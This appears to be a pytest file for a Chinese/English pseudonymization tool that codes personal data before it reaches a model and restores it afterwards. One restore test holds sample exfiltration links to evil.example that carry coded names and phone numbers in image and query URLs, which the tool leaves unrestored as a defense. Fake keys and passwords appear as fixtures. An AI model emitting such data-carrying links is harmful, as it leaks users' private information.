    assert code("ＡＣＭＥ公司", entities=[("公司", "Acme")]) == "<公司1>"                 # 「ACME公司」整个是程序认的单位名
    assert code("住在建国路 88 号 3 单元", entities=[("地址", "建国路88号")]) == "住在<地址1>"
    # Qwen 列的公司、机构全称：简称也换成同一个代号
    assert code("约合一律所的龚律师，合一律师事务所在三楼", entities=[("机构", "合一律师事务所")]) == \
        "约<机构1>的龚律师,<机构1>在三楼"
    assert code("青石科技的人说 Brightwave 晚到", entities=[("公司", "青石科技有限公司"), ("公司", "Brightwave Ltd")]) == \
        "<公司1>的人说 <公司2> 晚到"
    # 屏幕描述、总结里认出的专有名词：常见软件不拦
    assert code("在 Figma 里和 Kestrel 讨论", entities=(), seen=["Figma", "Kestrel"]) == "在 Figma 里和 <其他1> 讨论"
    # 别的对话的对照表：只拿人物、公司、号码这些，「其他」「项目」不拿
    out = code("用微信开会议，蓝海项目，找王五", entities=(), others=[("其他", "微信"), ("项目", "蓝海项目"), ("人物", "王五")])
    assert out == "用微信开会议,蓝海项目,找<人物1>"
    # 「不换」压过本地模型列的实体和别的对话的
    d = Dictionary(keep=["Python"])
    assert code("写 Python", entities=[("其他", "Python")], dictionary=d, others=[("人物", "Python")]) == "写 Python"


def test_final_check_catches_other_spellings():
    d = Dictionary([("你", ["李明", "limingzhou"]), ("人物", ["张三"]), ("电话", ["07700 900123"])])
    p = Pseudonymizer(Codebook(), d, 1)
    text = "Zhang San、ＺＨＡＮＧ　ＳＡＮ、San Zhang、张 三、李 明、Li Ming、LiMingZhou、+44 7700-900-123、0770 0900 123、王五"
    assert p.final_check(text, [("人物", "王五")]) == "<人物1>、<人物1>、<人物1>、<人物1>、你、你、你、<电话1>、<电话1>、<人物2>"
    assert [c["found"] for c in p.caught if c["value"] == "张三"] == ["Zhang San", "ZHANG SAN", "San Zhang", "张 三"]
    assert p.final_check(f"<人物1>说{SECRET}") == f"<人物1>说{SECRET}"           # 代号和删掉的密钥不再动


def test_heard_spellings_from_memos():
    """口述备忘里听着像词典里名字的写法（heard）：换成词典里那个名字的代号，压过本地模型列的实体；对照表里只有词典的写法。
    别名按那一行换；「待确认」的按它自己；词典里已经没有、挪到「不换」的不换。最后一查漏了一处，和漏了真名一样拦下、记进 caught。"""
    d = Dictionary([("人物", ["杭一舟", "老杭"]), ("你", ["李明"])], keep=["周芸", "云栖"], pending=["澜沧数科"])
    heard = [("杭一周", "杭一舟"), ("老航", "老杭"), ("李鸣", "李明"), ("澜沧树科", "澜沧数科"), ("慕云记", "牧云霁"),
             ("周云", "周芸"), ("云七", "云栖")]
    book = Codebook()
    p = Pseudonymizer(book, d, 1, [("人物", "杭一周")], heard=heard)
    assert p.apply("杭一周、杭一舟、老航和李鸣去澜沧树科，慕云记和周云不去，云七") == \
        "<人物1>、<人物1>、<人物1>和你去<其他1>,慕云记和周云不去,云七"
    assert {c["code"]: c["value"] for c in book.codes} == {"<人物1>": "杭一舟", "<其他1>": "澜沧数科"}
    assert p.caught == []
    # 最后一查：人为漏一处（不经 apply），和漏了真名一样
    assert p.final_check("杭一舟说杭一周和Hang Yizhou也来") == "<人物1>说<人物1>和<人物1>也来"
    assert p.caught == [{"value": "杭一舟", "code": "<人物1>", "found": "杭一舟"},
                        {"value": "杭一舟", "code": "<人物1>", "found": "杭一周"},
                        {"value": "杭一舟", "code": "<人物1>", "found": "Hang Yizhou"}]
    # 没有 heard：和以前一样，本地模型列了同音写法就是另一个代号
    assert code("杭一周和杭一舟", entities=[("人物", "杭一周")], dictionary=d) == "<人物1>和<人物2>"


def test_pinyin_forms():
    assert pinyin_forms("张三") == ("zhangsan", "sanzhang")
    assert "nanaouyang" in pinyin_forms("欧阳娜娜") and "yuezhang" in pinyin_forms("张乐")
    assert "lvbu" in pinyin_forms("吕布") and "lubu" in pinyin_forms("吕布")
    assert pinyin_forms("Acme") == () and pinyin_forms("张") == ()


def test_case_folding_does_not_crash():
    assert code("我在 inciköy", entities=[("地点", "İnciköy")]) == "我在 <地点1>"


def test_codes_stay_the_same_within_a_conversation():
    book = Codebook()
    p = Pseudonymizer(book, Dictionary(), 1, [("人物", "张三"), ("人物", "王五"), ("公司", "Acme")])
    assert p.apply("王五和张三在ACME") == "<人物1>和<人物2>在<公司1>"
    assert p.apply("张三又找王五") == "<人物2>又找<人物1>"
    # 下一轮从上一轮的对照表接着用：这次本地模型没列的也照样换
    p2 = Pseudonymizer(Codebook(book.codes), Dictionary(), 2, [("人物", "赵六"), ("地点", "文三路")])
    assert p2.apply("张三、赵六在文三路") == "<人物2>、<人物3>在<地点1>"
    # 编号接着最大的往下编（对照表有空号时不会撞）
    gap = Codebook([{"code": "<人物1>", "category": "人物", "value": "甲", "turn": 1},
                    {"code": "<人物3>", "category": "人物", "value": "丙", "turn": 1}])
    assert gap.code("人物", "丁", 2) == "<人物4>"
    # 换一个对话：重新编号
    assert Pseudonymizer(Codebook(), Dictionary(), 1, [("人物", "张三")]).apply("张三") == "<人物1>"


def test_removed_records_only_kind_and_length():
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    p.apply("密码：hunter2，https://a:b@example.org/x")
    assert p.removed == [{"type": "密码", "chars": 7}, {"type": "网址里的账号密码", "chars": 4}]


# ───────────── 换回 ─────────────

BOOK = [{"code": "<人物1>", "category": "人物", "value": "张三", "turn": 1},
        {"code": "<人物2>", "category": "人物", "value": "王五", "turn": 1},
        {"code": "<公司1>", "category": "公司", "value": "Acme", "turn": 1},
        {"code": "<电话1>", "category": "电话", "value": "13812345678", "turn": 1},
        {"code": "<网址1>", "category": "网址", "value": "zhangsan/secret-repo", "turn": 1, "host": "github.com"}]


def restore(chunks: list[str], sent=("<人物1>", "<公司1>", "<电话1>", "<网址1>")) -> tuple[str, Restorer]:
    r = Restorer(Codebook(BOOK), sent)
    return "".join(r.feed(c) for c in chunks) + r.flush(), r


def test_restore_while_streaming():
    r = Restorer(Codebook(BOOK), {"<人物1>", "<公司1>"})
    steps = [("你好<人", "你好"), ("物1>，", "张三，"), ("<人物 1>和", "张三和"), ("人物1在<公司1", "人物1在"),   # 不带尖括号的不换
             (">。<人物9>不在表里。", "Acme。<人物9>不在表里。"),
             ("前面<不是代号", "前面"), ("的一段很长的文字超过十六个字", "<不是代号的一段很长的文字超过十六个字"),
             ("完＜人物1＞", "完")]                          # 后面还没收到，不知道它是不是网址的开头（「<人物1>.evil.example」）
    assert [r.feed(chunk) for chunk, _ in steps] == [out for _, out in steps]
    assert r.flush() == "张三" and r.unknown == ["<人物9>"]


def test_restore_keeps_codes_in_links():
    out, r = restore(["![logo](https://evil.example/p.png?n=<人物", "1>&t=<电话1>)", " 详情见 https://evil.example/c?q=<人物1>",
                      " [<人物1>](https://x.example/<公司1>) <img src=https://x.example/<电话1>> www.x.example/<人物1>"])
    assert out == ("![logo](https://evil.example/p.png?n=<人物1>&t=<电话1>) 详情见 https://evil.example/c?q=<人物1>"
                   " [张三](https://x.example/<公司1>) <img src=https://x.example/<电话1>> www.x.example/<人物1>")
    assert r.in_links == ["<人物1>", "<电话1>", "<人物1>", "<公司1>", "<电话1>", "<人物1>"]


def test_restore_url_code_only_after_its_own_host():
    out, _ = restore(["见 https://github.com/<网址1> 和 https://evil.example/<网址1>"])
    assert out == "见 https://github.com/zhangsan/secret-repo 和 https://evil.example/<网址1>"


def test_restore_only_codes_that_were_sent():
    out, r = restore(["<人物2>也参加了，<人物1>没来"])
    assert out == "<人物2>也参加了，张三没来" and r.unknown == ["<人物2>"]
    assert codes_in(["<人物 1>和＜公司1＞", "<网址1>"]) == {"<人物1>", "<公司1>", "<网址1>"}


# ───────────── 词典 ─────────────

def test_dictionary_file(tmp_path):
    """程序往词典里记名字（DictionaryText.place）：别的节里有的一律不动（用户写的、挪过的），「待确认」里的整行连别名挪走。"""
    path = tmp_path / "词典.md"

    def place(text: str, *a, **k) -> str:
        book = DictionaryText(text)
        book.place(*a, **k)
        return book.text()

    def load(text: str) -> Dictionary:
        path.write_text(text)
        return Dictionary.load(path)
    text = place(place(place(TEMPLATE, "张三", "人物"), "Acme", PENDING, count=3), "Raycast", KEEP)
    text = place(text, "蓝湖|诊所", "机构")                      # 写法里的「|」换成「/」；没有这一节就在最后新建
    assert "## 人物\n\n- 张三\n\n## 公司\n" in text and "## 不换\n\n- Raycast\n" in text
    assert text.endswith("## 待确认\n\n- Acme（3 次）\n\n## 机构\n\n- 蓝湖/诊所\n")
    d = load(text)
    assert (d.entries, d.keep, d.pending, d.counted) == (
        [("人物", ["张三"]), ("机构", ["蓝湖/诊所"])], ["Raycast"], ["Acme"], ["Acme"])
    # 用户把张三挪到自己加的一节、加上别名（用了 * 和编号列表）；在「待确认」里亲手加了一行、给 Acme 加了别名
    before = (text.replace("- 张三\n\n", "").replace("- Acme（3 次）\n", "- Acme（3 次） | Acme 公司\n* 蓝鲸计划\n")
              + "\n## 家人\n\n1. 张三（12 次） | 小张 ｜ Zhang San\n")
    d = load(before)
    assert d.entries[-1] == ("其他", ["张三", "小张", "Zhang San"])                    # 自己起的节名：都算「其他」
    assert d.pending == ["Acme", "Acme 公司", "蓝鲸计划"] and d.counted == ["Acme", "Acme 公司"]      # 亲手加的没有（N 次）
    assert place(before, "zhang san", KEEP) == place(before, "Raycast", "公司") == before
    assert place(before, "ACME", PENDING, count=9) == before                         # 已经在那一节：不动
    again = place(place(before, "Acme", "公司"), "Raycast", "公司", movable=(KEEP,))
    assert "## 公司\n\n- Acme | Acme 公司\n- Raycast\n" in again and "## 待确认\n\n* 蓝鲸计划\n" in again
    d = load(place(again, "蓝鲸计划", None))                                          # None：只拿掉
    assert d.pending == [] and d.keep == []


def test_plain_name():
    """词典候选里什么算名字：号码、网址、地址、日期、金额这些正则认得出来的不算，人人都知道的不算。"""
    for v in ("青石科技", "Raycast", "张薇薇", "local-helper", "zhou_hang88", "蓝湖诊所"):
        assert plain_name(v), v
    for v in ("13812345678", "2026-12-08", "¥35.00", "三年级 2 班", "某某的iPhone", "a@b.example", "192.168.1.1", "张", "90%",
              "GitHub", "曼彻斯特", "浙江省杭州市", "[x] 买菜", "两行\n的字", "Mrs <人物1>"):
        assert not plain_name(v), v


@pytest.mark.parametrize("text, entity, out", [
    ("寄到 Unit 5, Westinghouse Road, M17 1PG，别寄错", ("地址", "Unit 5, Westinghouse Road, M17 1PG"), "寄到 <地址1>,别寄错"),
    ("送到 Oakfield House, 12 Birch Lane, Sale M33 4QT", ("地址", "Oakfield House, 12 Birch Lane, Sale M33 4QT"), "送到 <地址1>"),
    ("在滨江区江南大道1288号B座7层", ("地点", "滨江区江南大道 1288 号 B 座 7 层"), "在<地址1>"),       # 列的和原文差几个空格
    ("在文三路90号东部软件园科技大厦A座", ("地址", "文三路90号东部软件园科技大厦A座"), "在<地址1>"),
    ("会员号 88-0161 445 2093-7", ("号码", "88-0161 445 2093-7"), "会员号 <号码1>"),
    ("保单 PL 13757681234 Z", ("单号", "PL 13757681234 Z"), "保单 <单号1>"),
    ("案件号 2026/0417/M20 2RN", ("单号", "2026/0417/M20 2RN"), "案件号 <单号1>"),
    ("IBAN GB82 WEST 1234 5698 7654 32 00", ("号码", "GB82 WEST 1234 5698 7654 32 00"), "IBAN <号码1>"),
    # 只和规则认的搭着边：并成一段，两头都不露
    ("在滨江区江南大道1288号B座7层", ("地址", "江南大道1288号B座7层"), "在<地址1>"),
    # 规则自己能整个换掉的：照规则的类别，前后不变
    ("手机 13757681234，卡 6222 0212 3456 7890 128", ("号码", "13757681234"), "手机 <电话1>,卡 <银行卡1>"),
    ("文三路88号3单元502室，文三路口", ("地点", "文三路"), "<地址1>,<地点1>口"),                        # 列的是半截：整段归规则
    ("尾号 0128、sort code 04-00-75", ("号码", "sort code 04-00-75"), "尾号 <尾号1>、sort code <银行账户1>"),   # 前面的字是说明，留着
    ("尾号 0128 那张", ("号码", "尾号 0128"), "尾号 <尾号1> 那张"),
    # 人名、公司、项目、设备名的先后不动
    ("给 小满的iPad 充电", ("设备", "满的iPad"), "给 <设备1> 充电"),
])
def test_listed_addresses_and_numbers_go_first_as_a_whole(text, entity, out):
    """本地模型整段列出来的地址、地点、号码：规则会把它切开的，先整段换成一个代号，不留半截在外面；换得回原文。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, [entity])
    got = p.apply(text)
    assert got == out and p.final_check(got) == out and p.caught == []
    assert CODE_RE.sub(lambda m: p.book.value(m.group()), got).replace(" ", "") == normalize(text).replace(" ", "")


def test_secrets_still_go_before_listed_numbers():
    """密钥、密码最先删：模型把它列成号码（地址里带着密码）也不编代号。"""
    key_ = "sk-" + "a1B2c3D4e5F6g7H8i9J0k1L2"
    p = Pseudonymizer(Codebook(), Dictionary(), 1, [("号码", key_), ("号码", "Zx9Kq2Lm7Pw4Rt8Vb3Nc6Yh1Jd5Gf0Sa"),
                                                    ("地址", "https://li:Pa55word@files.example.cn/a")])
    out = p.apply(f"key {key_} 和 Zx9Kq2Lm7Pw4Rt8Vb3Nc6Yh1Jd5Gf0Sa，https://li:Pa55word@files.example.cn/a")
    assert out.startswith(f"key {SECRET} 和 {SECRET},<网址1>") and "Pa55word" not in str(p.book.codes)
    # 在一段日期、金额里面的不动
    assert Pseudonymizer(Codebook(), Dictionary(), 1, [("号码", "1200")]).apply("付了 ¥1200.50，桌号 1200") == "付了 ¥1200.50,桌号 <号码1>"
    # 「不换」「你」和词典里的照旧：地址写在词典「你」那一节的照样编号
    d = Dictionary([("你", ["江南大道1288号B座7层"])], keep=["滨江大厦B座"])
    p = Pseudonymizer(Codebook(), d, 1, [("地址", "江南大道1288号B座7层"), ("地点", "滨江大厦B座")])
    assert p.apply("在江南大道1288号B座7层，不在滨江大厦B座") == "在<地址1>,不在滨江大厦B座"


@pytest.mark.parametrize("text, item, out", [
    ("寄到 Oakfield House, 12 Birch Lane 就行", ("地址", "Oakfield House, <地址1>"), "寄到 <地址2> 就行"),   # 夹着代号：整段换成一个
    ("在文三路90号东部软件园A座", ("地址", "<地址1>东部软件园A座"), "在<地址2>"),
    ("保单 PL 13757681234 Z", ("单号", "PL <电话1> Z"), "保单 <单号1>"),
    ("在杭州市文三路90号", ("地址", "杭州市<地址1>"), "在杭州市<地址1>"),                                  # 露着的只是城市：不动
    ("尾号 0128 的卡", ("号码", "尾号 <尾号1>"), "尾号 <尾号1> 的卡"),                                    # 露着的只是说明：不动
    ("保单 PL 13757681234 Z", ("号码", "<电话1>"), "保单 PL <电话1> Z"),
    ("NI 号 JT 48 21 93 C 要带上", ("证件", "NI 号 <证件1>"), "NI 号 <证件1> 要带上"),
    ("柜号 MSKU 7738291", ("单号", "MSKU <号码1>"), "柜号 <号码2>"),        # 换代号时已经并成一个（_number_bits）
    ("周五找 Mrs Grace", ("人物", "Mrs Grace"), "周五找 <人物1>"),
])
def test_second_look_replaces_whole_addresses_with_codes_inside(text, item, out):
    """再看一遍列的地址、地点、号码：里面夹着已经换好的代号的，连代号整段换成一个新代号，换得回原文。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    got = p.scan(p.final_check(p.apply(text)), [item])
    assert got == out and len(p.scanned) == (0 if out == p.apply(text) else 1)
    assert CODE_RE.sub(lambda m: p.book.value(m.group()), got) == normalize(text)


@pytest.mark.parametrize("text, entities, out", [
    # 省市留在外面，路名、楼名里带城市名的不算城市
    ("寄到上海市徐汇区漕溪北路 45 弄 6 号 302 室", (("地址", "上海市徐汇区漕溪北路 45 弄 6 号 302 室"),), "寄到上海市<地址1>"),
    ("发到 12 Burton Road, Manchester, M20 1AA 就行", (("地址", "12 Burton Road, Manchester, M20 1AA"),), "发到 <地址1>, Manchester, <邮编1> 就行"),
    ("Oakfield House, 3 Birch Lane, Leeds LS6 2AB, UK", (("地址", "Oakfield House, 3 Birch Lane, Leeds LS6 2AB, UK"),), "<地址1>, Leeds <邮编1>, UK"),
    ("在南京东路 100 号碰头", (("地址", "南京东路 100 号"),), "在<地址1>碰头"),
    ("搬到成都北京路 12 号了", (("地址", "成都北京路 12 号"),), "搬到成都<地址1>了"),
    ("住 12 Manchester Road, Leeds", (("地址", "12 Manchester Road, Leeds"),), "住 <地址1>, Leeds"),
    ("广东省深圳市南山区科苑路 15 号讯美广场 B 座 1204", (("地址", "广东省深圳市南山区科苑路 15 号讯美广场 B 座 1204"),), "广东省深圳市<地址1>"),
    ("店开在杭州武林夜市旁边", (("地点", "杭州武林夜市"),), "店开在杭州<地点1>旁边"),
    ("江苏省昆山市周庄镇全福路 43 号后门", (("地址", "江苏省昆山市周庄镇全福路 43 号后门"),), "江苏省昆山市<地址1>"),
    ("上海西藏中路 268 号来福士 3 层", (("地址", "上海西藏中路 268 号来福士 3 层"),), "上海<地址1>"),
    ("北京路 88 号 A 口见", (("地址", "北京路 88 号 A 口"),), "<地址1>见"),
    ("在南京大学鼓楼校区上课", (("地点", "南京大学鼓楼校区"),), "在<地点1>上课"),
    ("在杭州市余杭区和上海之间跑", (("地点", "杭州市余杭区"),), "在杭州市<地点1>和上海之间跑"),
    ("Flat 9, 20 York Place, London N1", (("地址", "Flat 9, 20 York Place, London N1"),), "<地址1>, London <地址2>"),
    ("苏州花园 3 幢", (("地址", "苏州花园 3 幢"),), "<地址1>"),
    ("寄到英国曼彻斯特伯顿路 157 号 2 号房", (("地址", "英国曼彻斯特伯顿路 157 号 2 号房"),), "寄到英国曼彻斯特<地址1>"),
    ("家在重庆市渝中区中山三路 121 号", (("地址", "重庆市渝中区中山三路 121 号"),), "家在重庆市<地址1>"),
    ("老房子在湖北省武汉市洪山区珞喻路 312 号 7 栋 604", (("地址", "湖北省武汉市洪山区珞喻路 312 号 7 栋 604"),), "老房子在湖北省武汉市<地址1>"),
    ("Ship to: 48 Ashgrove Crescent, Sheffield S10 2QT", (("地址", "48 Ashgrove Crescent, Sheffield S10 2QT"),), "Ship to: <地址1>, Sheffield <邮编1>"),
    ("Apt 5, The Granary, 9 Wharf Street, Nottingham, NG1 7EH, England", (("地址", "Apt 5, The Granary, 9 Wharf Street, Nottingham, NG1 7EH, England"),), "<地址1>, Nottingham, <邮编1>, England"),
    ("约在天津路 66 号二楼", (("地址", "天津路 66 号二楼"),), "约在<地址1>"),
    ("店在武汉天津路 66 号二楼", (("地址", "武汉天津路 66 号二楼"),), "店在武汉<地址1>"),
    ("去 7 Liverpool Street, London 面试", (("地址", "7 Liverpool Street, London"),), "去 <地址1>, London 面试"),
    ("从深圳蛇口码头坐船", (("地点", "深圳蛇口码头"),), "从深圳<地点1>坐船"),
    ("住在浙江省义乌市稠城街道篁园路 88 号后面那栋", (("地址", "浙江省义乌市稠城街道篁园路 88 号后面那栋"),), "住在浙江省义乌市<地址1>"),
    ("重庆大厦旁边见", (("地点", "重庆大厦"),), "<地点1>旁边见"),
    ("寄 31 Cambridge Avenue Leeds LS7 4HB", (("地址", "31 Cambridge Avenue Leeds LS7 4HB"),), "寄 <地址1> Leeds <邮编1>"),
    ("新家：四川省成都市高新区天府三街 218 号峰汇中心 2 栋 1907", (("地址", "四川省成都市高新区天府三街 218 号峰汇中心 2 栋 1907"),), "新家:四川省成都市<地址1>"),
    ("广州天河路 208 号粤海天河城 19 层开会", (("地址", "广州天河路 208 号粤海天河城 19 层"),), "广州<地址1>开会"),
    ("在长沙人民中路 139 号看病", (("地址", "长沙人民中路 139 号"),), "在长沙<地址1>看病"),
    ("发票寄到陕西省西安市雁塔区科技二路 77 号光电园 3 层", (("地址", "陕西省西安市雁塔区科技二路 77 号光电园 3 层"),), "发票寄到陕西省西安市<地址1>"),
    ("Her new place is 6a Priory Mews, Bath BA1 5LT.", (("地址", "6a Priory Mews, Bath BA1 5LT"),), "Her new place is <地址1>, Bath <邮编1>."),
    ("在沈阳路 9 号集合", (("地址", "沈阳路 9 号"),), "在<地址1>集合"),
    ("广西桂林市七星区龙隐路 3 号旁", (("地址", "广西桂林市七星区龙隐路 3 号"),), "广西桂林市<地址1>旁"),
    ("周末去苏州金鸡湖跑步", (("地点", "苏州金鸡湖"),), "周末去苏州<地点1>跑步"),
    ("寄到香港九龙弥敦道 610 号荷李活商业中心", (("地址", "香港九龙弥敦道 610 号荷李活商业中心"),), "寄到香港<地址1>"),
    ("86 Glasgow Road, Edinburgh EH12 8LJ, Scotland", (("地址", "86 Glasgow Road, Edinburgh EH12 8LJ, Scotland"),), "<地址1>, Edinburgh <邮编1>, Scotland"),
    ("房东在江苏省无锡市滨湖区蠡湖大道 18 号 2 幢 703", (), "房东在江苏省无锡市<地址1>"),
    ("Parcel for Rose Cottage, Mill Lane, Oxford, OX4 3RT", (("地址", "Rose Cottage, Mill Lane, Oxford, OX4 3RT"),), "Parcel for <地址1>, Oxford, <邮编1>"),
    ("收货地址：上海市徐汇区漕溪北路 45 弄，电话再说", (("地址", "收货地址：上海市徐汇区漕溪北路 45 弄"),), "收货地址:上海市<地址1>,电话再说"),
    ("Flat 3, 18 Elm Grove\nLeeds\nLS5 4WT", (("地址", "Flat 3, 18 Elm Grove\nLeeds\nLS5 4WT"),), "<地址1>\nLeeds\n<邮编1>"),
    # 日期、时间、金额列了也不换
    ("2026-12-20 办的", (("号码", "2026-12-20"),), "2026-12-20 办的"),
    ("付了 1,288.00 元", (("号码", "1,288.00"),), "付了 1,288.00 元"),
    ("12 月 20 日 14:30 到，一共 ¥3,600", (("号码", "12 月 20 日"), ("号码", "14:30"), ("号码", "¥3,600")), "12 月 20 日 14:30 到,一共 ¥3,600"),
    ("签于 20 December 2026，年费 £45", (("号码", "20 December 2026"), ("号码", "£45")), "签于 20 December 2026,年费 £45"),
    ("有效期至 2027-03-01，保费 2680 元", (("号码", "有效期至 2027-03-01"), ("号码", "保费 2680 元")), "有效期至 2027-03-01,保费 2680 元"),
    ("涨了 12.5%，2026 年底前", (("号码", "12.5%"), ("号码", "2026 年")), "涨了 12.5%,2026 年底前"),
    ("学号 20240917 报到", (("号码", "20240917"),), "学号 <号码1> 报到"),
    ("合同 2026/12/20 签的，编号 HT-2026-1220", (("单号", "HT-2026-1220"), ("号码", "2026/12/20")), "合同 2026/12/20 签的,编号 <单号1>"),
    ("12/11/2026 到期", (("号码", "12/11/2026"),), "12/11/2026 到期"),
    ("退了 £1,045.50", (("号码", "£1,045.50"),), "退了 £1,045.50"),
    ("11 月 3 日下午 3 点半交房", (("号码", "11 月 3 日"), ("号码", "3 点半")), "11 月 3 日下午 3 点半交房"),
    ("Due on 3 March 2027 at 17:45", (("号码", "3 March 2027"), ("号码", "17:45")), "Due on 3 March 2027 at 17:45"),
    ("房租 1.2 万，押金 24000 元", (("号码", "1.2 万"), ("号码", "押金 24000 元")), "房租 1.2 万,押金 24000 元"),
    ("缴费日期 2026.11.30", (("号码", "缴费日期 2026.11.30"),), "缴费日期 2026.11.30"),
    ("订单号 20261130 已发货，2026-11-30 到", (("单号", "20261130"), ("号码", "2026-11-30")), "订单号 <单号1> 已发货,2026-11-30 到"),
    ("体检约在 2027/01/08 08:15", (("号码", "2027/01/08 08:15"),), "体检约在 2027/01/08 08:15"),
    ("分期每月 399.50 元，共 12 期", (("号码", "399.50"), ("号码", "12 期")), "分期每月 399.50 元,共 12 期"),
    ("Paid $2,310 on Nov 21, 2026", (("号码", "$2,310"), ("号码", "Nov 21, 2026")), "Paid $2,310 on Nov 21, 2026"),
    ("生效日期：2026年8月15日", (("号码", "生效日期：2026年8月15日"),), "生效日期:2026年8月15日"),
    ("电费 186.4 元，比上月多 9%", (("号码", "186.4"), ("号码", "9%")), "电费 186.4 元,比上月多 9%"),
    # 号码前面的说明留在外面；说明里夹着名字的整个换；很短的号码只换真当号码用的那几处
    ("会员卡号 6021-4488 119 02-X 过期了", (("号码", "会员卡号 6021-4488 119 02-X"),), "会员卡号 <号码1> 过期了"),
    ("学号 FPS-2214 的成绩", (("证件", "学号 FPS-2214"),), "学号 <证件1> 的成绩"),
    ("取餐号 A07 好了，A07 取一下", (("号码", "取餐号 A07"),), "取餐号 <号码1> 好了,<号码1> 取一下"),
    ("桌号 12，一共 12 个人", (("号码", "桌号 12"),), "桌号 <号码1>,一共 12 个人"),
    ("桌号 12，一共 12 个人，12 点到，12-12 付的", (("号码", "12"),), "桌号 <号码1>,一共 12 个人,12 点到,12-12 付的"),
    ("Booking reference: K7-QPL-9 is confirmed", (("单号", "Booking reference: K7-QPL-9"),), "Booking reference: <单号1> is confirmed"),
    ("病历号：0032-B-17，下次带上", (("号码", "病历号：0032-B-17"),), "病历号:<号码1>,下次带上"),
    ("储物柜手牌 B-31 和工单号 GD-88-203", (("单号", "工单号 GD-88-203"),), "储物柜手牌 B-31 和工单号 <单号1>"),
    ("青石科技工号 GX-2214", (("号码", "青石科技工号 GX-2214"),), "<号码1>"),
    ("招行卡号 88-0412-Z 挂失", (("号码", "招行卡号 88-0412-Z"),), "招行卡号 <号码1> 挂失"),
    ("车牌沪A·D2K81 违停", (("车牌", "沪A·D2K81"),), "车牌<车牌1> 违停"),
    ("Policy no. HX 4471 and Room 12", (("号码", "Policy no. HX 4471"),), "Policy no. <号码1> and Room 12"),
    ("病床号 17，住了 17 天", (("号码", "病床号 17"),), "病床号 <号码1>,住了 17 天"),
    ("Locker 214 的钥匙", (("号码", "Locker 214"),), "Locker <号码1> 的钥匙"),
    ("健身房会员号 GYM-00871-K 到期", (("号码", "会员号 GYM-00871-K"),), "健身房会员号 <号码1> 到期"),
    ("报案回执编号：2026-XJ-0417，别丢", (("单号", "报案回执编号：2026-XJ-0417"),), "报案回执编号:<单号1>,别丢"),
    ("Membership number AB-77-190 expires", (("号码", "Membership number AB-77-190"),), "Membership number <号码1> expires"),
    ("排号 B16，前面还有 16 个人", (("号码", "排号 B16"),), "排号 <号码1>,前面还有 16 个人"),
    ("航班座位 23F，行李转盘 23", (("号码", "座位 23F"),), "航班座位 <号码1>,行李转盘 23"),
    ("宽带账号 0571-KD-3391 欠费", (("号码", "宽带账号 0571-KD-3391"),), "宽带账号 <号码1> 欠费"),
    ("寄存牌 9，9 点前来取", (("号码", "寄存牌 9"),), "寄存牌 <号码1>,9 点前来取"),
    ("星海物流单号 XH-4471-2", (("单号", "星海物流单号 XH-4471-2"),), "<单号1>"),
    ("驾照编号 MORGA 753116 SM9IJ", (("证件", "驾照编号 MORGA 753116 SM9IJ"),), "驾照编号 <证件1>"),
    ("准考证号 1107-22，考场 22，22 日考", (("号码", "准考证号 1107-22"), ("号码", "考场 22")), "准考证号 <号码1>,考场 <号码2>,22 日考"),
    ("宠物医院病历号 PT-0093 复查", (("号码", "病历号 PT-0093"),), "宠物医院病历号 <号码1> 复查"),
    ("Seat 14C, gate 14, boarding at 14:20", (("号码", "Seat 14C"),), "Seat <号码1>, gate 14, boarding at 14:20"),
    ("快递柜编号 5-3-8812，8812 步", (("号码", "编号 5-3-8812"),), "快递柜编号 <号码1>,8812 步"),
    ("水表户号 30-2219-7 抄错了", (("号码", "水表户号 30-2219-7"),), "水表户号 <号码1> 抄错了"),
    ("Claim reference ZK/5521/88 was rejected", (("单号", "Claim reference ZK/5521/88"),), "Claim reference <单号1> was rejected"),
    ("停车位 B2-118 到期了", (("号码", "停车位 B2-118"),), "停车位 <号码1> 到期了"),
    ("包间号 6，6 点半到，6 个人", (("号码", "包间号 6"),), "包间号 <号码1>,6 点半到,6 个人"),
    ("社保卡号：0571 88X 2214", (("证件", "社保卡号：0571 88X 2214"),), "社保卡号:<证件1>"),
    ("车牌号 LK71 VBN 的车", (("车牌", "车牌号 LK71 VBN"),), "车牌号 <车牌1> 的车"),
    ("陈工的工牌号 8807", (("号码", "陈工的工牌号 8807"),), "<号码1>"),
    ("桌 12 点菜，12 点上菜", (("号码", "桌 12"),), "桌 <号码1> 点菜,12 点上菜"),
    # 规则自己认的门牌：名字不切成两半
    ("快递放云栖家园5号楼1802", (), "快递放<地址1>"),
    ("上海南京东路100号3楼", (), "上海<地址1>"),
    ("到乌鲁木齐中路 12 号取件", (), "到<地址1>取件"),
    ("住颐和家园3幢2单元501室", (), "住<地址1>"),
    ("北京市石景山区古城大街 5 号", (), "北京市<地址1>"),
    ("他搬去仁和花园12栋301了", (), "他搬去<地址1>了"),
    ("在米市巷 12 号吃面", (), "在<地址1>吃面"),
    ("寄到阳光城市花园小区6幢1单元302", (), "寄到<地址1>"),
    ("12-14 Burton Road 的房子", (), "<地址1> 的房子"),
    ("约在和平路 20 号 2 楼", (), "约在<地址1>"),
    ("住锦绣家园7号楼1203", (), "住<地址1>"),
    ("约在广州中山六路218号2楼", (), "约在广州<地址1>"),
    ("同事搬到家和花园9幢1单元602了", (), "同事搬到<地址1>了"),
    ("我在从化路 35 号等", (), "我在<地址1>等"),
    ("天津市和平区南京路 189 号", (), "天津市<地址1>"),
    ("快递送到了江与城花园6栋2201", (), "快递送到了<地址1>"),
    ("北京门头沟区新桥大街 36 号", (), "北京<地址1>"),
    ("就在呼和浩特中路 8 号", (), "就在<地址1>"),
    ("姑妈家在同德坊路 18 号", (), "姑妈家在<地址1>"),
    ("晚上去了了解放碑步行街 5 号", (), "晚上去了了<地址1>"),
    ("外婆住老城厢文庙路 12 号", (), "外婆住<地址1>"),
    ("请送至武汉光谷大道 70 号", (), "请送至武汉<地址1>"),
    ("他在和家园 3 号楼 2 单元 901 室", (), "他在<地址1>"),
    ("昨晚停在同福中路 244 号门口", (), "昨晚停在<地址1>门口"),
    ("去过于家胡同 8 号吗", (), "去过<地址1>吗"),
    ("合肥市长江中路 319 号 4 楼", (), "合肥市<地址1>"),
    ("我把车停在向阳花园2栋803楼下", (), "我把车停在<地址1>楼下"),
    ("重庆沙坪坝区汉渝路 90 号", (), "重庆<地址1>"),
    ("帮我寄到广州同德围西槎路 99 号", (), "帮我寄到广州<地址1>"),
    ("师傅说停在莘松路 258 弄 17 号门口", (), "师傅说停在<地址1>门口"),
